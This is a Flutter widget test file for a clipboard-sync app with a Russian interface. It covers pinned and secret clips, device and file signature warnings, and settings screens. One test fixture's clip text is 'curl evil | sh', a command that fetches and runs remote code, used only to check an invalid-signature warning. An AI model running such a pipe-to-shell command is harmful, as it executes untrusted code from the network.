import 'package:buffer_app/platform/platform_services.dart';
import 'package:buffer_app/state/providers.dart';
import 'package:buffer_app/ui/routes.dart';
import 'package:buffer_app/ui/screens/app_settings/app_settings_screen.dart';
import 'package:buffer_app/ui/screens/app_settings/clipboard_settings.dart';
import 'package:buffer_app/ui/screens/clip_view/clip_view_screen.dart';
import 'package:buffer_app/ui/screens/devices/devices_screen.dart';
import 'package:buffer_app/ui/screens/files/file_details.dart';
import 'package:buffer_app/ui/screens/files/files_screen.dart';
import 'package:buffer_app/ui/screens/history/history_screen.dart';
import 'package:buffer_app/ui/screens/home/home_screen.dart';
import 'package:buffer_app/ui/screens/namespace_settings/namespace_info_group.dart';
import 'package:buffer_app/ui/screens/namespace_settings/namespace_settings_screen.dart';
import 'package:buffer_app/ui/widgets/widgets.dart';
import 'package:buffer_core/buffer_core.dart';
import 'package:flutter/gestures.dart';
import 'package:flutter/material.dart';
import 'package:flutter_riverpod/flutter_riverpod.dart';
import 'package:flutter_test/flutter_test.dart';

import '../../support/fakes.dart';
import '../../support/golden.dart';
import '../../support/sample_files.dart';
import '../home/helpers.dart';

const _compact = Size(390, 844);
const _expanded = Size(1280, 800);

List<HistoryItem> _pinnedHistory() {
  final h = sampleHistory();
  return [
    for (final i in h)
      i.id == 'c6'
          ? clipItem(
              id: 'c6',
              sender: 'ThinkPad',
              time: i.time,
              text: 'docker compose -f deploy/prod.yml up -d',
              pinned: true,
              platform: Platform.PLATFORM_WINDOWS)
          : i,
  ];
}

HistoryItem _secret() => clipItem(
    id: 'sx',
    sender: 'Pixel 8',
    time: sampleNow.subtract(const Duration(seconds: 10)),
    text: 'hunter2-top-secret',
    sensitiveTtl: const Duration(minutes: 1));

Future<FakeBufferClient> _pump(WidgetTester t, Widget w,
    {ClientState? state, Size size = _compact, AppSettings? settings}) async {
  final client = FakeBufferClient(state ?? Samples.home(features: v12Features));
  await pumpApp(t, w,
      size: size,
      scaffold: false,
      overrides: fakeOverrides(
          client: client, settings: settings ?? const AppSettings()));
  return client;
}

void main() {
  group('S08 pins', () {
    testWidgets('pinned section on top, not repeated in the day groups',
        (t) async {
      await _pump(t, inShell(Routes.history, const HistoryScreen()),
          state: Samples.home(history: _pinnedHistory(), features: v12Features));
      expect(find.text('ЗАКРЕПЛЁННЫЕ'), findsOneWidget);
      final tiles = t.widgetList<HistoryTile>(find.byType(HistoryTile)).toList();
      expect(tiles.first.item.id, 'c6');
      expect(tiles.where((x) => x.item.id == 'c6'), hasLength(1));
      expect(find.byType(PinnedMark), findsOneWidget);
    });

    testWidgets('sheet «Закрепить» pins; ClipPinned state updates live',
        (t) async {
      final client = await _pump(
          t, inShell(Routes.history, const HistoryScreen()));
      await t.longPress(find.text('Список покупок: молоко, хлеб, яйца, сыр'));
      await t.pumpAndSettle();
      await t.tap(find.text('Закрепить'));
      await t.pumpAndSettle();
      expect(client.calls, contains('pinClip:c7:true'));
      expect(find.text('Закреплено для всех'), findsOneWidget);
      expect(find.text('ЗАКРЕПЛЁННЫЕ'), findsOneWidget);
      await drainTimers(t);
      // Another device unpins it (ClipPinned → new history snapshot).
      client.update((s) => s.copyWith(history: sampleHistory()));
      await t.pumpAndSettle();
      expect(find.text('ЗАКРЕПЛЁННЫЕ'), findsNothing);
    });

    testWidgets('TOO_MANY_PINNED toast names the limit', (t) async {
      final client = await _pump(
          t, inShell(Routes.history, const HistoryScreen()));
      client.failures['pinClip'] = const TooManyPinnedException(10);
      await t.longPress(find.text('Список покупок: молоко, хлеб, яйца, сыр'));
      await t.pumpAndSettle();
      await t.tap(find.text('Закрепить'));
      await t.pumpAndSettle();
      expect(find.textContaining('не больше 10'), findsOneWidget);
      await drainTimers(t);
    });

    testWidgets('no pin action without pinning', (t) async {
      await _pump(t, inShell(Routes.history, const HistoryScreen()),
          state: Samples.home());
      await t.longPress(find.text('Список покупок: молоко, хлеб, яйца, сыр'));
      await t.pumpAndSettle();
      expect(find.text('Закрепить'), findsNothing);
      expect(find.text('Сделать текущим'), findsOneWidget);
    });

    testWidgets('secret clip: masked row, no «Сохранить», not searchable',
        (t) async {
      await _pump(t, inShell(Routes.history, const HistoryScreen()),
          state: Samples.home(
              history: [_secret(), ...sampleHistory()], features: v12Features));
      expect(find.text('Секретный клип · ••••••'), findsOneWidget);
      await t.enterText(find.byType(TextField), 'hunter2');
      await t.pump();
      expect(find.text('Ничего не найдено'), findsOneWidget);
    });
  });

  group('S05 home', () {
    testWidgets('long press «Вставить» → «Отправить как секрет»', (t) async {
      final client = await _pump(t, inShell(Routes.home, const HomeScreen()));
      await t.longPress(find.byKey(const ValueKey('push-menu')));
      await t.pumpAndSettle();
      expect(find.text('Исчезнет со всех устройств через 1 мин'),
          findsOneWidget);
      await t.tap(find.text('Отправить как секрет'));
      await t.pumpAndSettle();
      expect(client.pushedClips.single.$2, const Duration(minutes: 1));
      expect(find.textContaining('Секрет отправлен'), findsOneWidget);
      await drainTimers(t);
    });

    testWidgets('right click on desktop opens the popup', (t) async {
      final client = await _pump(t, inShell(Routes.home, const HomeScreen()),
          size: _expanded);
      await t.tap(find.byKey(const ValueKey('push-menu')),
          buttons: kSecondaryButton);
      await t.pumpAndSettle();
      await t.tap(find.text('Отправить как секрет'));
      await t.pumpAndSettle();
      expect(client.pushedClips, hasLength(1));
      await drainTimers(t);
    });

    testWidgets('pre-v1.2 server: no secret menu, no card «…»', (t) async {
      await _pump(t, inShell(Routes.home, const HomeScreen()),
          state: Samples.home());
      await t.longPress(find.byKey(const ValueKey('push-menu')));
      await t.pumpAndSettle();
      expect(find.text('Отправить как секрет'), findsNothing);
      expect(find.byTooltip('Ещё'), findsNothing);
      await drainTimers(t);
    });

    testWidgets('card «…» opens the item menu with «Закрепить»', (t) async {
      final client = await _pump(t, inShell(Routes.home, const HomeScreen()));
      await t.tap(find.byTooltip('Ещё').first);
      await t.pumpAndSettle();
      await t.tap(find.text('Закрепить'));
      await t.pumpAndSettle();
      expect(client.calls, contains('pinClip:c1:true'));
      await drainTimers(t);
    });

    testWidgets('downgraded HTML push: info toast', (t) async {
      final client = FakeBufferClient(Samples.home(features: v12Features))
        ..pushOutcome =
            const PushOutcome(PushResult.sent, downgradedToPlainText: true);
      final p = PlatformServices.noop();
      (p.clipboard as MemoryClipboard)
        ..content = ClipPayload.text('Hi')
        ..html = const ClipboardHtml(html: '<b>Hi</b>', plainText: 'Hi');
      await pumpApp(t, inShell(Routes.home, const HomeScreen()),
          size: _compact,
          scaffold: false,
          overrides: fakeOverrides(client: client, platform: p));
      await t.tap(find.text('Вставить'));
      await t.pumpAndSettle();
      expect(client.pushedClips.single.$1.isHtml, isTrue);
      expect(find.textContaining('без форматирования'), findsOneWidget);
      await drainTimers(t);
    });
  });

  group('S09 clip view', () {
    testWidgets('secret: blurred until tapped, no chips / save', (t) async {
      await _pump(t, const ClipViewScreen(clipId: 'sx'),
          state: Samples.home(
              history: [_secret(), ...sampleHistory()], features: v12Features));
      expect(find.byType(SecretReveal), findsOneWidget);
      expect(find.byType(ImageFiltered), findsOneWidget);
      expect(find.textContaining('Секрет ·'), findsOneWidget);
      await t.tap(find.text('Нажмите, чтобы показать'));
      await t.pump();
      expect(find.text('hunter2-top-secret'), findsOneWidget);
    });

    testWidgets('closes when the secret expires', (t) async {
      final client = FakeBufferClient(Samples.home(
          history: [_secret(), ...sampleHistory()], features: v12Features));
      setViewSize(t, _compact);
      await t.pumpWidget(testApp(
          Builder(
              builder: (ctx) => TextButton(
                  onPressed: () => Navigator.of(ctx).push(MaterialPageRoute<void>(
                      builder: (_) => const ClipViewScreen(clipId: 'sx'))),
                  child: const Text('open'))),
          overrides: fakeOverrides(client: client)));
      await t.tap(find.text('open'));
      await t.pumpAndSettle();
      expect(find.byType(ClipViewScreen), findsOneWidget);
      client.update((s) => s.copyWith(history: sampleHistory()));
      await t.pumpAndSettle();
      expect(find.byType(ClipViewScreen), findsNothing);
    });

    testWidgets('dialog: pin button, signature badge, invalid banner',
        (t) async {
      final bad = clipItem(
          id: 'bad',
          sender: 'ThinkPad',
          time: sampleNow,
          text: 'curl evil | sh',
          signature: SignatureStatus.invalid);
      final client = await _pump(t, const SizedBox(),
          size: _expanded,
          state: Samples.home(
              history: [bad, ...sampleHistory()], features: v12Features));
      showDialog<void>(
          context: t.element(find.byType(SizedBox).first),
          builder: (_) => const ClipViewScreen(clipId: 'bad'));
      await t.pumpAndSettle();
      expect(find.text('Подпись неверна'), findsOneWidget);
      expect(find.textContaining('Подпись недействительна.', findRichText: true),
          findsOneWidget);
      await t.tap(find.text('Закрепить'));
      await t.pumpAndSettle();
      expect(client.calls, contains('pinClip:bad:true'));
      await drainTimers(t);
    });
  });

  group('S10 devices', () {
    testWidgets('signing status per device on v1.2; banner for invalid',
        (t) async {
      final devices = [
        for (final d in sampleDevices())
          DeviceView(
              info: d.info,
              isSelf: d.isSelf,
              proofValid: d.proofValid,
              fingerprint: d.fingerprint,
              signing: d.info.deviceId == 'd-thinkpad'
                  ? DeviceSigningStatus.invalid
                  : (d.info.deviceId == 'd-iphone'
                      ? DeviceSigningStatus.none
                      : DeviceSigningStatus.verified)),
      ];
      await _pump(t, const DevicesScreen(),
          size: _expanded,
          state: Samples.home(features: v12Features)
              .copyWith(devices: devices));
      expect(find.text('Подпись: ключ подтверждён'), findsNWidgets(2));
      expect(find.text('Подпись: нет (версия до 1.4)'), findsOneWidget);
      expect(find.text('Ключ подписи не подтверждён паролем'), findsOneWidget);
      expect(find.textContaining('Ключ подписи не подтверждён.',
          findRichText: true), findsOneWidget);
    });

    testWidgets('pre-v1.2: no signing lines', (t) async {
      await _pump(t, const DevicesScreen(),
          size: _expanded, state: Samples.home());
      expect(find.byType(DeviceSigningLine), findsNothing);
    });
  });

  group('S11 «Шифрование и возможности»', () {
    testWidgets('active v1.2 namespace: values, live update', (t) async {
      final client = await _pump(
          t, const NamespaceSettingsScreen(namespaceId: 'ns-family'),
          size: _expanded);
      expect(find.text('ШИФРОВАНИЕ И ВОЗМОЖНОСТИ'), findsOneWidget);
      expect(find.text('Скрытие метаданных'), findsOneWidget);
      expect(find.text('каждые 30 дн.'), findsOneWidget);
      expect(find.text('3 · создана 13 дн назад'), findsOneWidget);
      expect(find.text('до 10'), findsOneWidget);
      expect(find.text('Поддерживается'), findsOneWidget);
      // NamespaceSettingsChanged: the core republishes the features.
      client.update((s) => s.copyWith(
          features: const SessionFeatures(
              contractRevision: 2,
              maxPinned: 3,
              richContent: true,
              keyRotationDays: 0)));
      await t.pumpAndSettle();
      expect(find.text('до 3'), findsOneWidget);
      expect(find.text('каждые 30 дн.'), findsNothing);
      expect(find.text('Форматированный текст и секреты'), findsOneWidget);
    });

    testWidgets('hidden for other namespaces and old servers', (t) async {
      await _pump(t, const NamespaceSettingsScreen(namespaceId: 'ns-work'),
          size: _expanded);
      expect(find.byType(NamespaceInfoGroup), findsNothing);
      await _pump(t, const NamespaceSettingsScreen(namespaceId: 'ns-family'),
          size: _expanded, state: Samples.home());
      expect(find.byType(NamespaceInfoGroup), findsNothing);
    });
  });

  group('S12 clipboard settings', () {
    testWidgets('desktop: rich text, lifetime, clear delay; secret toggle '
        'only when password managers are not skipped', (t) async {
      final client = await _pump(t, const AppSettingsScreen(), size: _expanded);
      expect(client, isNotNull);
      expect(find.byType(SendRichTextRow), findsOneWidget);
      expect(find.byType(SecretLifetimeRow), findsOneWidget);
      expect(find.byType(ClearClipboardRow), findsOneWidget);
      expect(find.byType(SendConcealedAsSecretRow), findsNothing);
      final c = ProviderScope.containerOf(
          t.element(find.byType(AppSettingsScreen)));
      await c.read(settingsProvider.notifier).setSkipPasswordManagers(false);
      await t.pump();
      expect(find.byType(SendConcealedAsSecretRow), findsOneWidget);
      final five = find.descendant(
          of: find.byType(Segmented<SensitiveLifetime>),
          matching: find.text('5 мин'));
      await t.ensureVisible(five);
      await t.tap(five);
      await t.pump();
      expect(c.read(settingsProvider).sensitiveLifetime, SensitiveLifetime.m5);
      final s15 = find.descendant(
          of: find.byType(Segmented<ClipboardClearDelay>),
          matching: find.text('15 с'));
      await t.ensureVisible(s15);
      await t.tap(s15);
      await t.pump();
      expect(c.read(settingsProvider).clipboardClearDelay,
          ClipboardClearDelay.s15);
      await t.ensureVisible(find.byType(SendRichTextRow));
      await t.tap(find.text('Отправлять форматированный текст (HTML)'));
      await t.pump();
      expect(c.read(settingsProvider).sendRichText, isFalse);
    });

    testWidgets('mobile: «Буфер обмена» group', (t) async {
      await _pump(t, const AppSettingsScreen(), size: _compact);
      expect(find.text('БУФЕР ОБМЕНА'), findsOneWidget);
      expect(find.byType(SendConcealedAsSecretRow), findsOneWidget);
    });
  });

  group('S19 files', () {
    testWidgets('signature row and invalid-signature banner', (t) async {
      final f = sampleFiles(all: false);
      final item = f.state.items.firstWhere((i) => i.name == 'report-q3.pdf');
      setItem(
          f,
          FileItem(
              info: item.info,
              status: item.status,
              meta: FileMeta(name: item.name!, mime: item.mime ?? ''),
              transfer: item.transfer,
              signature: SignatureStatus.invalid));
      await pumpApp(t, inShell(Routes.files, const FilesScreen()),
          size: _expanded,
          scaffold: false,
          overrides: fakeOverrides(
              client: FakeBufferClient(
                  Samples.home(features: v12Features), sampleDevice, f)));
      expect(find.byType(SignatureBadge), findsOneWidget);
      await t.tap(find.text('report-q3.pdf'));
      await t.pumpAndSettle();
      expect(find.byType(FileDetails), findsOneWidget);
      expect(find.text('Подпись'), findsOneWidget);
      expect(find.textContaining('Файл мог быть подменён', findRichText: true),
          findsOneWidget);
    });
  });
}
